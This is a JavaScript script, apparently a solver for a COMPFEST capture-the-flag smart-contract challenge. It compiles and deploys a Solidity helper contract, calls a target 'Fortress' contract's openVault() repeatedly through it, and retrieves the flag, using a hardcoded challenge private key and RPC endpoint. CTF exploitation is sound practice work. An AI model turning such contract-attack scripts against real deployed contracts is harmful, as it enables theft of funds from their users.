const { ethers } = require("ethers");
const solc = require("solc");

const RPC_URL = "http://ctf.compfest.id:7401/ad1bf28c-d586-404e-a2c7-51b2339558af";
const PRIVKEY = "ce4f2efed23609ecb35685356c1218cadf664dea6cf77f68b59c58234f2bb6c0";
const SETUP_CONTRACT_ADDR = "0xef3ef89B6d8501C7413750C8D52347690CF06444";
const FORTRESS_ADDR = "0x7E2502219012325B7e0b0dA8C625F1585a1Da564";

const provider = new ethers.providers.JsonRpcProvider(RPC_URL);
const wallet = new ethers.Wallet(PRIVKEY, provider);

const delay = ms => new Promise(r => setTimeout(r, ms));

async function main() {
    console.log("Deploying Helper contract...");

    // Inline helper contract
    const helperSource = `
    // SPDX-License-Identifier: MIT
    pragma solidity ^0.8.20;
    interface Fortress { function openVault() external; }
    contract Helper {
        Fortress public fortress;
        constructor(address _fortress) { fortress = Fortress(_fortress); }
        function triggerNoShares() external { fortress.openVault(); }
    }
    `;

    // Compile helper contract
    const input = {
        language: "Solidity",
        sources: { "Helper.sol": { content: helperSource } },
        settings: { outputSelection: { "*": { "*": ["abi", "evm.bytecode"] } } }
    };
    const output = JSON.parse(solc.compile(JSON.stringify(input)));
    const contractFile = output.contracts["Helper.sol"]["Helper"];
    const abi = contractFile.abi;
    const bytecode = contractFile.evm.bytecode.object;

    // Deploy helper
    const factory = new ethers.ContractFactory(abi, bytecode, wallet);
    const helper = await factory.deploy(FORTRESS_ADDR);
    await helper.deployTransaction.wait();
    console.log("Helper deployed at:", helper.target || helper.address);

    // Setup contract to check solved status and flag
    const setup = new ethers.Contract(
        SETUP_CONTRACT_ADDR,
        [
            "function isSolved() view returns (bool)",
            "function getFlag() view returns (string)"
        ],
        wallet
    );

    let solved = await setup.isSolved();
    let attempts = 0;
    const maxAttempts = 100;

    while (!solved && attempts < maxAttempts) {
        attempts++;
        console.log(`Attempt #${attempts} triggering NoShares...`);

        try {
            // Manual gas limit to avoid estimation issues
            const tx = await helper.triggerNoShares({ gasLimit: 1_000_000 });
            await tx.wait();
        } catch (e) {
            console.log("openVault() reverted or failed, continuing...");
        }

        solved = await setup.isSolved();
        if (solved) {
            const flag = await setup.getFlag();
            console.log("🎉 Challenge solved!");
            console.log("🎯 FLAG:", flag);
            break;
        }

        // Small delay to prevent rapid-fire node errors
        await delay(500);
    }

    if (!solved) {
        console.log("⚠️ Challenge not solved after max attempts. You may need a different call order.");
    }
}

main().catch(console.error);
